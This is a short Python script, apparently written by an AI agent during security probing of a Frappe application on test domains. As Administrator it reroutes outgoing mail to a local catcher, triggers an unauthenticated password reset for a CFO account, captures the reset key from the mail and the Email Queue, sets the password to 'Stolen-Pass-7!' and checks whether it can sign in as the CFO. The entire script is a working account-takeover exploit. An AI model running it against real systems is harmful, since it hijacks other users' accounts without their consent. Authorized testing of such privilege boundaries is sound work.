exec(open("/private/tmp/claude-501/s/566968045456/scratchpad/hp/lib.py").read())
from mailbox import Mailbox
import re,requests
a=Frappe()
sh("Client Script on approval form",lambda:a.insert({"doctype":"Client Script","name":"probe-cs","__newname":"probe-cs","dt":"TwoB Approval Request","view":"Form","enabled":1,"script":"// probe"})["name"])
print("=== Administrator's own mail server, 'forgot password' of the CFO (business user)")
with Mailbox() as box:
    sh("Administrator sets outgoing account",lambda:a.insert({"doctype":"Email Account","email_account_name":"probe","email_id":"probe@policy.test","enable_outgoing":1,"default_outgoing":1,"smtp_server":"host.docker.internal","smtp_port":box.port,"no_smtp_authentication":1,"use_tls":0,"use_ssl_for_outgoing":0})["name"])
    g=Frappe(user=None)
    sh("anyone: forgot password for cfo",lambda:g.call("frappe.core.doctype.user.user.reset_password",user="cfo@policy.test"))
    m=box.wait(1,40); txt=m[0][1] if m else ""
    k=re.search(r"key=([0-9a-f]{40,64})\b",txt); print("link seen by the mail server owner:",bool(k))
    q=a.get_list("Email Queue",[],["name","message"]); body=" ".join(x["message"] or "" for x in q); print("Email Queue rows readable by Administrator:",len(q),"link inside:","update-password" in body or "key" in body)
    if k:
        sh("set password with the link",lambda:g.call("frappe.core.doctype.user.user.update_password",new_password="Stolen-Pass-7!",key=k.group(1)))
        try: Frappe("cfo@policy.test","Stolen-Pass-7!"); print("SIGNED IN AS CFO: True")
        except FrappeError as e: print("login refused",e)
